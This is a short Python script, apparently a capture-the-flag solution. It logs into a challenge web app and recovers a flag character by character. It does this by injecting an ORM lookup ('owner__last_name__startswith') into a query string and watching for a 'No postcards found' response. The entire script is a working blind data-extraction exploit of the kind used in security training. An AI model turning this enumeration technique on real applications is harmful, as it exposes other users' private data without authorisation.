import requests

USERNAME = "test123456test123456"
PASSWORD = "test123456test123456"

session = requests.Session()
r = session.post("https://web.kazet.cc:52025/login/", data={"username": USERNAME, "password": PASSWORD})
print(f"Session made: {r.status_code}")

flag_found = False
symbols = list(map(chr, range(33, 126)))
sequence = []

while not flag_found:
    for i in range(len(symbols)):
        # We skip # and & symbols because URL ignores what is written after them
        if i == 2 or i == 5:
            continue
        url = f"https://web.kazet.cc:52025/?owner__last_name__startswith=FLAG{{{''.join(sequence) + symbols[i]}"
        print(url)
        response = session.get(url)

        if "<p>No postcards found.</p>" not in response.text:
            sequence.append(symbols[i])
            if symbols[i] == '}':
                flag_found = True
            break

print(f"FLAG: FLAG{{{''.join(sequence)}")

